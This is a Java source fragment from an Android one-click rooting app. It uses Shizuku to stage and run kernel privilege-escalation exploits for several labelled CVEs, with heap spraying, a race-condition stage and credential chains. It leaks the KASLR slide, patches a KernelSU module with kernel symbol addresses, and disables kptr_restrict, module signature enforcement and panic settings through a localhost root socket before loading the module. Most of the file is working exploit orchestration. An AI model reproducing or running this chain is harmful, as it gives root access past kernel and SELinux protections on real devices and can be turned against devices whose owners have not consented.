            log("root identity: " + rootIdentity.replace("\n", " | "));
            if (!rootIdentity.contains("uid=0(root)") || !rootIdentity.contains("context=u:r:ksu:s0"))
                throw new IllegalStateException(manager.getDisplayName() + " root 身份验收失败");
            // Check from a fresh shell without env/timeout, which bypass
            // mksh's access() preflight and can hide broken cached credentials.
            String directSu = shell("/system/bin/su -c id").trim();
            log("direct su identity: " + directSu.replace("\n", " | "));
            if (!directSu.contains("uid=0(root)") || !directSu.contains("context=u:r:ksu:s0"))
                throw new IllegalStateException(
                        "普通 shell su 验收失败；请重启设备后重新提权，避免复用旧 " + manager.getDisplayName() + " 模块");
            return grant;
    }

    private Map<String, Long> loadSymbols(String assetName) throws Exception {
        return parseSymbolMap(readAsset(assetName));
    }

    static Map<String, Long> parseSymbolMap(byte[] data) {
        Map<String, Long> map = new HashMap<>(180000);
        for (String line : new String(data, StandardCharsets.UTF_8).split("\n")) {
            String s = line.trim();
            String[] parts = s.split("\\s+", 3);
            if (parts.length < 2) continue;
            try {
                long value = Long.parseUnsignedLong(parts[0], 16);
                String name;
                if (parts.length == 3 && parts[1].length() == 1
                        && Character.isLetter(parts[1].charAt(0))) {
                    name = parts[2];
                } else {
                    int sp = s.indexOf(' ');
                    name = s.substring(sp + 1).trim();
                }
                map.put(name, value);
            } catch (NumberFormatException ignored) {}
        }
        return map;
    }

    private static byte[] patchModule(byte[] raw, Map<String, Long> symbols, long slide) {
        ByteBuffer b = ByteBuffer.wrap(raw).order(ByteOrder.LITTLE_ENDIAN);
        long shoff = b.getLong(0x28);
        int shentsize = b.getShort(0x3a) & 0xffff;
        int shnum = b.getShort(0x3c) & 0xffff;
        int shstr = b.getShort(0x3e) & 0xffff;
        int symSec = -1, modInfoSec = -1;
        for (int i = 0; i < shnum; i++) {
            int p = (int)(shoff + (long) i * shentsize);
            int type = b.getInt(p + 4);
            if (type == 2) symSec = i;
        }
        if (symSec < 0) throw new IllegalStateException("module 无 symtab");
        int shstrHdr = (int)(shoff + (long) shstr * shentsize);
        int shstrOff = (int)b.getLong(shstrHdr + 24);
        int shstrSize = (int)b.getLong(shstrHdr + 32);
        for (int i = 0; i < shnum; i++) {
            int p = (int)(shoff + (long) i * shentsize);
            int nameOff = b.getInt(p);
            if (nameOff <= 0 || nameOff >= shstrSize) continue;
            int end = shstrOff + nameOff;
            while (end < shstrOff + shstrSize && raw[end] != 0) end++;
            String name = new String(raw, shstrOff + nameOff,
                    end - shstrOff - nameOff, StandardCharsets.UTF_8);
            if (".modinfo".equals(name)) modInfoSec = i;
        }
        int symHdr = (int)(shoff + (long) symSec * shentsize);
        int symOff = (int)b.getLong(symHdr + 24);
        int symSize = (int)b.getLong(symHdr + 32);
        int link = b.getInt(symHdr + 40);
        int strHdr = (int)(shoff + (long) link * shentsize);
        int strOff = (int)b.getLong(strHdr + 24);
        int strSize = (int)b.getLong(strHdr + 32);
        int patched = 0;
        int repaired = 0;
        int undefined = 0;
        for (int p = symOff; p + 24 <= symOff + symSize; p += 24) {
            int nameOff = b.getInt(p);
            int shndx = b.getShort(p + 6) & 0xffff;
            if (shndx == 0xffff) {
                if (modInfoSec < 0) throw new IllegalStateException(
                        "module 含损坏节索引但无 .modinfo");
                b.putShort(p + 6, (short)modInfoSec);
                repaired++;
                continue;
            }
            if (nameOff <= 0 || nameOff >= strSize) continue;
            int end = strOff + nameOff;
            while (end < strOff + strSize && raw[end] != 0) end++;
            String name = new String(raw, strOff + nameOff, end - strOff - nameOff,
                    StandardCharsets.UTF_8);
            if (shndx != 0) continue;
            undefined++;
            Long value = symbols.get(name);
            if (value == null) continue;
            b.putShort(p + 6, (short)0xfff1);
            b.putLong(p + 8, value + slide);
            patched++;
        }
        if (patched == 0) throw new IllegalStateException(
                "模块符号补丁为空（未定义=" + undefined + "，匹配=" + patched + "）");
        if (repaired > 0) {
            Log.i("HOneClick", "module repaired section indexes=" + repaired);
        }
        return raw;
    }

    private String shell(String command) throws Exception {
        Process p = shellProcess(command);
        try (OutputStream ignored = p.getOutputStream()) {
        }
        ByteArrayOutputStream stdout = new ByteArrayOutputStream();
        ByteArrayOutputStream stderr = new ByteArrayOutputStream();
        Thread[] readers = new Thread[]{
                new Thread(() -> drainProcessStream(p, false, stdout), "honor-stdout"),
                new Thread(() -> drainProcessStream(p, true, stderr), "honor-stderr")
        };
        for (Thread reader : readers) reader.start();
        boolean exited = p.waitFor(20, TimeUnit.MINUTES);
        int code = exited ? p.exitValue() : -1;
        if (!exited) p.destroy();
        for (Thread reader : readers) reader.join(10000);
        String out = new String(stdout.toByteArray(), StandardCharsets.UTF_8);
        String err = new String(stderr.toByteArray(), StandardCharsets.UTF_8);
        if (code != 0)
            logError("命令返回 " + code + (err.isBlank() ? "" : "：" + err.trim()));
        else if (!err.isBlank())
            log("stderr: " + err.trim());
        if (!exited) throw new IllegalStateException("shell 命令执行超时");
        return out + err;
    }

    private Process shellProcess(String command) throws Exception {
        IBinder binder = Shizuku.getBinder();
        if (binder == null || !binder.pingBinder())
            throw new IllegalStateException("Shizuku binder 不可用");
        IShizukuService service = IShizukuService.Stub.asInterface(
                new ShizukuBinderWrapper(binder));
        IRemoteProcess remote = service.newProcess(
                new String[]{"sh", "-c", command},
                new String[]{"PATH=/system/bin:/system/xbin:/data/adb/ksu/bin",
                        "HOME=/data/local/tmp", "TMPDIR=/data/local/tmp",
                        "HONOR_WORK=" + (WORK == null ? "/data/local/tmp/honor" : WORK)},
                "/data/local/tmp");
        if (remote == null) throw new IllegalStateException("Shizuku 拒绝启动 shell");
        return new RemoteProcess(remote);
    }

    private void stageAsset(String name, String dest, String mode) throws Exception {
        Process p = shellProcess("cat > '" + dest + "'; chmod " + mode + " '" + dest + "'");
        try (InputStream in = getAssets().open(name); OutputStream out = p.getOutputStream()) {
            byte[] buffer = new byte[65536];
            int n;
            while ((n = in.read(buffer)) > 0) {
                out.write(buffer, 0, n);
            }
            out.flush();
        }
        int code = p.waitFor();
        if (code != 0) {
            String error = readAll(p.getErrorStream());
            logError("[文件失败] " + name + " exit=" + code + "\n" + error);
            throw new IllegalStateException("stage failed: " + name);
        }
    }

    private void prepareWorkDirectory() throws Exception {
        String candidate = "/data/local/tmp/honor-run-"
                + Long.toHexString(System.nanoTime());
        shell("mkdir -m 711 '" + candidate + "'");
        String check = shell("test -d '" + candidate
                + "' && test -w '" + candidate + "' && echo WORKDIR_OK");
        if (!check.contains("WORKDIR_OK"))
            throw new IllegalStateException("无法创建可写工作目录：" + candidate);
        WORK = candidate;
        log("staging=" + WORK);
    }

    private void stageBytes(String name, byte[] data, String mode) throws Exception {
        Process p = shellProcess("cat > '" + WORK + "/" + name + "'; chmod " + mode + " '" + WORK + "/" + name + "'");
        try (OutputStream out = p.getOutputStream()) { out.write(data); out.flush(); }
        int code = p.waitFor();
        if (code != 0) {
            String error = readAll(p.getErrorStream());
            logError("[文件失败] " + name + " exit=" + code + "\n" + error);
            throw new IllegalStateException("stage bytes failed: " + name);
        }
    }

    private byte[] readAsset(String name) throws Exception {
        try (InputStream in = getAssets().open(name)) { return readAllBytes(in); }
    }

    private static byte[] readAllBytes(InputStream in) throws Exception {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        copy(in, out);
        return out.toByteArray();
    }

    private static String readAll(InputStream in) throws Exception {
        return new String(readAllBytes(in), StandardCharsets.UTF_8);
    }

    private static void copy(InputStream in, OutputStream out) throws Exception {
        byte[] b = new byte[65536]; int n;
        while ((n = in.read(b)) > 0) out.write(b, 0, n);
    }

    private static void drainProcessStream(
            Process process, boolean stderr, OutputStream out) {
        try {
            InputStream in = stderr
                    ? process.getErrorStream() : process.getInputStream();
            copy(in, out);
        } catch (Throwable ignored) {
        }
    }

    private static String hex(long v) { return "0x" + Long.toHexString(v); }
    private static String emptyAsUnknown(String s) {
        return s == null || s.isEmpty() ? "未知" : s;
    }
    private static String toHex(byte[] bytes) {
        StringBuilder out = new StringBuilder(bytes.length * 2);
        for (byte b : bytes) out.append(String.format("%02x", b & 0xff));
        return out.toString();
    }
    private static byte[] hexToBytes(String hex) {
        byte[] out = new byte[hex.length() / 2];
        for (int i = 0; i < out.length; i++)
            out[i] = (byte)Integer.parseInt(hex.substring(i * 2, i * 2 + 2), 16);
        return out;
    }

    private static final class RemoteProcess extends Process {
        private final IRemoteProcess remote;
        private OutputStream stdin;
        private InputStream stdout;
        private InputStream stderr;
        private Integer exitCode;

        RemoteProcess(IRemoteProcess remote) { this.remote = remote; }

        @Override
        public synchronized OutputStream getOutputStream() {
            if (stdin == null) {
                try {
                    stdin = new ParcelFileDescriptor.AutoCloseOutputStream(
                            remote.getOutputStream());
                } catch (Throwable t) {
                    throw new RuntimeException("打开远程 stdin 失败", t);
                }
            }
            return stdin;
        }

        @Override
        public synchronized InputStream getInputStream() {
            if (stdout == null) {
                try {
                    stdout = new ParcelFileDescriptor.AutoCloseInputStream(
                            remote.getInputStream());
                } catch (Throwable t) {
                    throw new RuntimeException("打开远程 stdout 失败", t);
                }
            }
            return stdout;
        }

        @Override
        public synchronized InputStream getErrorStream() {
            if (stderr == null) {
                try {
                    stderr = new ParcelFileDescriptor.AutoCloseInputStream(
                            remote.getErrorStream());
                } catch (Throwable t) {
                    throw new RuntimeException("打开远程 stderr 失败", t);
                }
            }
            return stderr;
        }

        @Override
        public synchronized int waitFor() throws InterruptedException {
            try {
                exitCode = remote.waitFor();
                return exitCode;
            } catch (Throwable t) {
                throw new RuntimeException("等待远程进程失败", t);
            }
        }

        @Override
        public synchronized boolean waitFor(long timeout, TimeUnit unit)
                throws InterruptedException {
            try {
                boolean exited = remote.waitForTimeout(timeout, unit.toString());
                if (exited) exitCode = remote.exitValue();
                return exited;
            } catch (Throwable t) {
                throw new RuntimeException("限时等待远程进程失败", t);
            }
        }

        @Override
        public synchronized int exitValue() {
            try {
                if (exitCode == null) exitCode = remote.exitValue();
                return exitCode;
            } catch (Throwable t) {
                throw new IllegalThreadStateException("远程进程仍在运行");
            }
        }

        @Override
        public void destroy() {
            try {
                remote.destroy();
            } catch (Throwable ignored) {}
        }

        @Override
        public boolean isAlive() {
            try {
                return remote.alive();
            } catch (Throwable ignored) {
                return false;
            }
        }
    }

    private void stage(String name) {
        stage(name, Math.min(94, progressValue + 10));
    }

    private void stage(String name, int targetProgress) {
        progress(Math.max(progressValue, Math.min(100, targetProgress)));
        ui.post(() -> uiState.startStage(name));
    }

    private void progress(int p) {
        progressValue = p;
        ui.post(() -> uiState.setProgress(p));
    }

    private void log(String s) {
        Log.i("HOneClick", s);
        ui.post(() -> uiState.appendLog(s, false));
    }

    private void logError(String s) {
        Log.e("HOneClick", s);
        ui.post(() -> uiState.appendLog(s, true));
    }

    private void setKernelState(String label, StatusTone tone) {
        ui.post(() -> uiState.updateManager(label, uiState.getManagerInstalled(), tone));
    }

    private void setSystemStatus(String title, String detail, boolean active) {
        setSystemStatus(title, detail,
                active ? StatusTone.READY : StatusTone.RUNNING, active);
    }

    private void setSystemStatus(String title, String detail, StatusTone tone, boolean active) {
        ui.post(() -> uiState.setStatus(title, detail, tone, active));
    }

    private void setSystemStatus(UiText title, UiText detail, StatusTone tone, boolean active) {
        ui.post(() -> uiState.setStatus(title, detail, tone, active));
    }

    private String legacyKey(SupportedKernelSpec spec) {
        String v = spec.getVersion();
        if (v.contains("g928d1bb4f1d7")) return "109";
        if (v.contains("ge186062ea75f")) return "115";
        return "117";
    }

    private void runCve99491Pipeline(String kernel) throws Exception {
        SupportedKernelSpec spec = SupportedKernels.find(kernel);
        if (spec == null || !spec.getRoutes().contains(ExploitChoice.CVE_99491))
            throw new IllegalStateException("当前内核不支持 CVE-2026-99491：" + kernel);
        String expAsset = spec.getExpAsset();
        String expName = spec.getExpName();
        String buildLabel = expAsset.startsWith("exp/") ? expAsset.substring(4) : "";
        String symsAsset = buildLabel.isEmpty()
                ? manager.getKoSyms117()
                : manager.getSymsDir() + "/" + buildLabel + ".txt";
        String lkmAsset = buildLabel.isEmpty()
                ? manager.getLegacyLkm().get(legacyKey(spec))
                : manager.getLkmDir() + "/" + buildLabel + ".ko";
        String devSyms = spec.getSymsName();
        String devLkm = spec.getLkmName();
        stage("准备 CVE-2026-99491 组件");
        stageAsset(expAsset, WORK + "/" + expName, "755");
        stageAsset("ko_patch", WORK + "/ko_patch", "755");
        stageAsset(symsAsset, WORK + "/" + devSyms, "644");
        stageAsset(lkmAsset, WORK + "/" + devLkm, "644");
        shell("cp " + WORK + "/ko_patch " + WORK + "/" + devSyms + " "
                + WORK + "/" + devLkm + " " + WORK + "/ksud "
                + WORK + "/root_stage.sh /data/local/tmp/"
                + " && chmod 755 /data/local/tmp/ko_patch /data/local/tmp/ksud"
                + " /data/local/tmp/root_stage.sh"
                + " && chmod 644 /data/local/tmp/" + devSyms
                + " /data/local/tmp/" + devLkm);

        stage("执行 CVE-2026-99491 SELinux 提权");
        String out = shell("cd " + WORK
                + " && ./" + expName + " --stage pwn --no-avc --spray 512");
        logImportantLines(out, "");
        if (!out.contains("LOADKSU DONE module_live=1"))
            throw new IllegalStateException("99491 permissive/模块加载失败");

        stage("初始化 " + manager.getDisplayName() + " 用户态");
        String grant = initializeKernelSU();
        log(grant.trim());
    }

    private int managerUapiForUar() {
        String key = manager.getKey();
        if ("kernelsu".equals(key)) return 5;   // v3.3.1
        if ("sukisu".equals(key)) return 7;     // v4.3.0-r2
        if ("finasu".equals(key)) return 7;     // v1.8.2
        return 6;
    }

    private String execRootSocket(String cmd, int timeoutMs) {
        try (java.net.Socket socket = new java.net.Socket()) {
            socket.connect(new java.net.InetSocketAddress("127.0.0.1", 14444), 3000);
            socket.setSoTimeout(timeoutMs);
            java.io.OutputStream out = socket.getOutputStream();
            out.write((cmd + "\n").getBytes(StandardCharsets.UTF_8));
            out.flush();
            socket.shutdownOutput();
            java.io.ByteArrayOutputStream buf = new java.io.ByteArrayOutputStream();
            byte[] chunk = new byte[4096];
            int n;
            while ((n = socket.getInputStream().read(chunk)) > 0) {
                buf.write(chunk, 0, n);
            }
            return buf.toString(StandardCharsets.UTF_8.name());
        } catch (Throwable t) {
            throw new IllegalStateException("root socket 14444 失败：" + t.getMessage());
        }
    }

    private void logTimerProgress(String delta) {
        for (String line : delta.split("\\r?\\n")) {
            String t = line.trim();
            if (t.isEmpty()) continue;
            if (t.contains("[fake]") || t.contains("[ksu]") || t.contains("KSU_")
                    || t.contains("hit=") || t.contains("fake cred")
                    || t.contains("panic_on_warn") || t.contains("parking")
                    || t.contains("kernel profile") || t.contains("late-load")
                    || t.contains("[-]") || t.contains("[+]")) {
                log("  " + (t.length() > 220 ? t.substring(0, 220) + "…" : t));
            }
        }
    }

    private void runCve98260EliPipeline(String kernel) throws Exception {
        stage("准备 CVE-2026-98260 组件");
        String pkg = manager.getPackageName();
        String pmPath = shell("pm path " + pkg + " 2>/dev/null || true").trim();
        if (!pmPath.contains("package:")) {
            throw new IllegalStateException("98260 late-load 需要已安装的 "
                    + manager.getDisplayName() + " 管理器，请先在 02 安装管理器");
        }
        String dir = "/data/local/tmp/honor-98260-eli";
        shell("mkdir -p " + dir + " && chmod 755 " + dir);
        String parked = probe("pidof timer 2>/dev/null").trim();
        if (!parked.isEmpty()) {
            throw new IllegalStateException("检测到已有 98260 timer 进程（pid " + parked
                    + "）；一次开机只能执行一次，请重启设备后再试");
        }
        stageAsset("98260/timer-5.15.194-ELI", dir + "/timer", "755");

        stage("执行 CVE-2026-98260 凭证链");
        String start = shell("cd " + dir + " && rm -f timer.log && ("
                + "WYSSE_MANAGER_PKG='" + pkg
                + "' /system/bin/setsid ./timer fake > timer.log 2>&1 </dev/null &) && echo STARTED");
        if (!start.contains("STARTED")) {
            throw new IllegalStateException("98260 timer 启动失败");
        }
        long deadline = System.currentTimeMillis() + 15 * 60 * 1000L;
        int seen = 0;
        boolean loaded = false;
        boolean parkedFailed = false;
        while (System.currentTimeMillis() < deadline) {
            Thread.sleep(1500);
            String all = probe("cat " + dir + "/timer.log 2>/dev/null");
            if (all == null) all = "";
            if (all.length() > seen) {
                String delta = all.substring(seen);
                seen = all.length();
                logTimerProgress(delta);
                if (all.contains("KSU_LOADED")) {
                    loaded = true;
                    break;
                }
                if (all.contains("parking without reap")) {
                    parkedFailed = true;
                    break;
                }
                if (all.contains("kernel profile not matched")) break;
            }
        }
        if (!loaded) {
            throw new IllegalStateException(parkedFailed
                    ? "98260 已停放进程，无法继续；请完整重启设备后再试"
                    : "98260 等待 root 超时或 kernel profile 不匹配，请重启设备后再试");
        }
        boolean moduleLive = shell(
                "grep -qi kernelsu /proc/modules && echo LIVE || echo OFF").contains("LIVE");
        if (!moduleLive) throw new IllegalStateException("98260 late-load 后未检测到 kernelsu 模块");

        stage("初始化 " + manager.getDisplayName() + " 用户态");
        String grant = initializeKernelSU();
        log(grant.trim());
    }

    private void logUarProgress(String delta) {
        for (String line : delta.split("\\r?\\n")) {
            String t = line.trim();
            if (t.isEmpty()) continue;
            if (t.contains("STAGEA_READY") || t.contains("PWN_SUCCESS")
                    || t.contains("PWN_FAILED") || t.contains("STEP_ALL_FAILED")
                    || t.contains("QUARANTINE") || t.contains("RACEPOST root=1")
                    || t.contains("STEPCAPS") || t.contains("STEPBTRIGGER")
                    || t.contains("STEP ROOT") || t.contains("STAGE A")) {
                log("  " + (t.length() > 220 ? t.substring(0, 220) + "…" : t));
            }
        }
    }

    private void runCve143204Pipeline(String kernel) throws Exception {
        stage("准备 CVE-2026-143204 组件");
        String existing = probe("pidof pwn_stage 2>/dev/null").trim();
        if (!existing.isEmpty()) {
            throw new IllegalStateException("检测到已有 143204 pwn_stage 进程（pid " + existing
                    + "）；一次开机只能执行一次，请重启设备后再试");
        }
        String base = "/data/local/tmp";
        String uarDir = base + "/honor-143204";
        shell("mkdir -p " + uarDir + " && chmod 755 " + uarDir);
        stageAsset("uar/pwn_stage-5.15.194-PGS", base + "/pwn_stage", "755");
        stageAsset("uar/root_payload-5.15.194-PGS", base + "/root_payload", "755");
        stageAsset("uar/ko_patch", WORK + "/ko_patch_uar", "755");
        stageAsset("uar/ksu-uar-5.15.194-PGS.ko", WORK + "/ksu-uar.ko", "644");
        shell("rm -f /data/local/tmp/pwn_auto.log /data/local/tmp/SLIDE_FLAG /data/local/tmp/ROOTED_FLAG");

        stage("执行 CVE-2026-143204 竞态提权");
        String start = shell("cd /data/local/tmp && ("
                + "setsid env REBIRTH_SCAN=1 REBIRTH_TIMING=1 ./pwn_stage > pwn_auto.log 2>&1 < /dev/null &)"
                + " && echo STARTED");
        if (!start.contains("STARTED")) {
            throw new IllegalStateException("143204 pwn_stage 启动失败");
        }
        long deadline = System.currentTimeMillis() + 6 * 60 * 1000L;
        int seen = 0;
        boolean success = false;
        String terminal = "";
        while (System.currentTimeMillis() < deadline) {
            Thread.sleep(2000);
            String all = probe("cat /data/local/tmp/pwn_auto.log 2>/dev/null");
            if (all == null) all = "";
            if (all.length() > seen) {
                String delta = all.substring(seen);
                seen = all.length();
                logUarProgress(delta);
                if (all.contains("PWN_SUCCESS")) {
                    success = true;
                    break;
                }
                if (all.contains("STEP_ALL_FAILED") || all.contains("PWN_FAILED")
                        || all.contains("STAGEA_INVALID") || all.contains("QUARANTINE")) {
                    terminal = all.contains("QUARANTINE") ? "QUARANTINE" : "FAILED";
                    break;
                }
            }
        }
        if (!success) {
            shell("pkill -x pwn_stage 2>/dev/null; pkill -x root_payload 2>/dev/null");
            throw new IllegalStateException("143204 竞态未命中（"
                    + (terminal.isEmpty() ? "超时" : terminal) + "），请完整重启设备后再试");
        }
        log("[+] 143204 竞态命中，root socket 应已就绪");

        stage("导出本次开机 kallsyms");
        String ksOut = null;
        for (int attempt = 0; attempt < 5; attempt++) {
            try {
                ksOut = execRootSocket(
                        "echo 0 > /proc/sys/kernel/kptr_restrict; "
                                + "cat /proc/kallsyms > /data/local/tmp/hc_ks_live.txt; "
                                + "chmod 666 /data/local/tmp/hc_ks_live.txt; "
                                + "echo KSMEM_LINES=$(wc -l < /data/local/tmp/hc_ks_live.txt)", 60000);
                break;
            } catch (Throwable t) {
                if (attempt == 4) throw t;
                Thread.sleep(1000);
            }
        }
        logImportantLines(ksOut, "");
        if (!ksOut.contains("KSMEM_LINES=")) {
            throw new IllegalStateException("143204 kallsyms 导出失败");
        }

        int uapi = managerUapiForUar();
        stage("修补 143204 KernelSU 模块");
        String vermagic = kernel + " SMP preempt mod_unload modversions aarch64";
        String patchCmd = WORK + "/ko_patch_uar " + WORK + "/ksu-uar.ko "
                + WORK + "/ksu-uar-patched.ko /data/local/tmp/hc_ks_live.txt '"
                + vermagic + "' " + uapi + "; echo __RC=$?";
        String patchOut = execRootSocket(patchCmd, 120000);
        logImportantLines(patchOut, "");
        if (!patchOut.contains("__RC=0")) {
            throw new IllegalStateException("143204 ko_patch 失败");
        }
        String checkOut = execRootSocket("ls -l " + WORK + "/ksu-uar-patched.ko; echo __RC=$?", 10000);
        if (!checkOut.contains("__RC=0")) {
            throw new IllegalStateException("143204 修补后的模块不存在");
        }

        stage("加载 " + manager.getDisplayName() + " 模块");
        String loadCmd = "echo 0 > /proc/sys/kernel/panic_on_oops 2>/dev/null; "
                + "echo 0 > /proc/sys/kernel/hung_task_panic 2>/dev/null; "
                + "echo 0 > /sys/module/module/parameters/sig_enforce 2>/dev/null; "
                + "dmesg -c >/dev/null 2>&1; "
                + "(setsid insmod " + WORK + "/ksu-uar-patched.ko > /data/local/tmp/hc_insmod.out 2>&1 < /dev/null &); "
                + "echo INSMOD_STARTED";
        String loadOut = execRootSocket(loadCmd, 30000);
        if (!loadOut.contains("INSMOD_STARTED")) {
            throw new IllegalStateException("143204 insmod 命令发送失败");
        }
        Thread.sleep(4000);
        String mods = probe("grep -i kernelsu /proc/modules 2>/dev/null");
        if (mods == null || mods.trim().isEmpty()) {
            String ins = probe("cat /data/local/tmp/hc_insmod.out 2>/dev/null");
            throw new IllegalStateException("143204 insmod 失败：" + ins.trim());
        }
        log("[*] modules: " + mods.trim());

        stage("初始化 " + manager.getDisplayName() + " 用户态");
        try {
            String grant = initializeKernelSU();
            log(grant.trim());
        } catch (Throwable t) {
            String su = probe("su -c id 2>/dev/null").trim();
            if (!su.contains("uid=0(root)") || !su.contains("u:r:ksu:s0")) {
                throw t;
            }
            log("[!] initializeKernelSU 失败但 su 可用：" + t.getMessage());
            log("direct su identity: " + su.replace("\n", " | "));
        }
    }

    private void runCve99235Pipeline(String kernel) throws Exception {
        SupportedKernelSpec spec = SupportedKernels.find(kernel);
        if (spec == null || !spec.getRoutes().contains(ExploitChoice.CVE_99235))
            throw new IllegalStateException("当前内核不支持 CVE-2026-99235：" + kernel);
        if (spec.getProfileAsset().isEmpty())
            throw new IllegalStateException("当前内核缺少 99235 profile：" + kernel);

        String previousLog = shell("cat /data/local/tmp/99235-progress.log 2>/dev/null || true").trim();
        if (!previousLog.isEmpty()) {
            log("上次 99235 进度（若上次设备重启，这就是重启前最后的日志）：");
            logLastLines(previousLog, 40);
        }

        stage("准备 CVE-2026-99235 组件");
        String buildLabel = spec.getExpAsset().startsWith("exp/")
                ? spec.getExpAsset().substring(4) : "";
        if (buildLabel.isEmpty())
            throw new IllegalStateException("99491 slide 资产配置缺失：" + kernel);
        String symsAsset = manager.getSymsDir() + "/" + buildLabel + ".txt";
        String lkmAsset = manager.getLkmDir() + "/" + buildLabel
                + (spec.getLkmPatched() ? "-pgoff.ko" : ".ko");
        stageAsset("exp99235", WORK + "/exp99235", "755");
        stageAsset(spec.getProfileAsset(), WORK + "/profile-99235", "644");
        stageAsset(spec.getExpAsset(), WORK + "/exp125", "755");
        stageAsset("ko_patch", WORK + "/ko_patch", "755");
        stageAsset(symsAsset, WORK + "/ko_syms-125.txt", "644");
        stageAsset(lkmAsset, WORK + "/ksu-template-125.ko", "644");

        stage("CVE-2026-99491 KASLR slide");
        String slideOut = shell("cd " + WORK + " && ./exp125 --stage slide --no-avc 2>&1");
        logImportantLines(slideOut, "");
        long slide = parseCve99235Slide(slideOut);
        if (slide < 0)
            throw new IllegalStateException("99491 slide 泄漏失败，无法启动 99235");
        log("99235 slide=0x" + Long.toHexString(slide));

        stage("补丁 " + manager.getDisplayName() + " 模块");
        String patchOut = shell("cd " + WORK
                + " && ./ko_patch ksu-template-125.ko ksu-patched-125.ko ko_syms-125.txt "
                + "0x" + Long.toHexString(slide) + " '" + kernel + "' 2>&1");
        logImportantLines(patchOut, "");
        if (!patchOut.contains("PATCHED=") || patchOut.contains("MISSING=0") == false)
            throw new IllegalStateException("ko_patch 失败：" + patchOut.trim());

        stage("执行 CVE-2026-99235 凭证链");
        String out = shell("cd " + WORK
                + " && CVE99235_PROFILE=" + WORK + "/profile-99235"
                + " CVE99235_RELEASE='" + kernel + "'"
                + " CVE99235_CPU=0"
                + " CVE99235_KO=" + WORK + "/ksu-patched-125.ko"
                + " ./exp99235 0x" + Long.toHexString(slide) + " 2>&1");
        logImportantLines(out, "");
        if (!out.contains("finit_module=0")) {
            String liveLog = shell("cat /data/local/tmp/99235-progress.log 2>/dev/null || true").trim();
            if (!liveLog.isEmpty()) {
                log("99235 最后进度：");
                logLastLines(liveLog, 40);
            }
            throw new IllegalStateException("CVE-2026-99235 模块加载失败");
        }

        stage("初始化 " + manager.getDisplayName() + " 用户态");
        String grant = initializeKernelSU();
        log(grant.trim());
    }

    private long parseCve99235Slide(String text) {
        for (String line : text.split("\\r?\\n")) {
            String s = line.trim();
            if (!s.startsWith("[*] slide=0x")) continue;
            try {
                return Long.parseUnsignedLong(
                        s.substring("[*] slide=0x".length()), 16);
            } catch (NumberFormatException ignored) {
            }
        }
        return -1;
    }

    private void showRootReady() {
        ui.post(() -> {
            uiState.setRootReady(true);
            uiState.updateManager("运行中", isOfficialManagerInstalled(), StatusTone.SUCCESS);
            uiState.setStatus("Root 已就绪",
                    UiText.of("%s root fd 验收通过 · 本次启动有效",
                            manager.getDisplayName()),
                    StatusTone.SUCCESS, true);
        });
    }

    private void launchPackage(String pkg) {
        Intent i = getPackageManager().getLaunchIntentForPackage(pkg);
        if (i != null) startActivity(i);
        else Toast.makeText(this, I18n.t("未安装：") + pkg, Toast.LENGTH_LONG).show();
    }
}
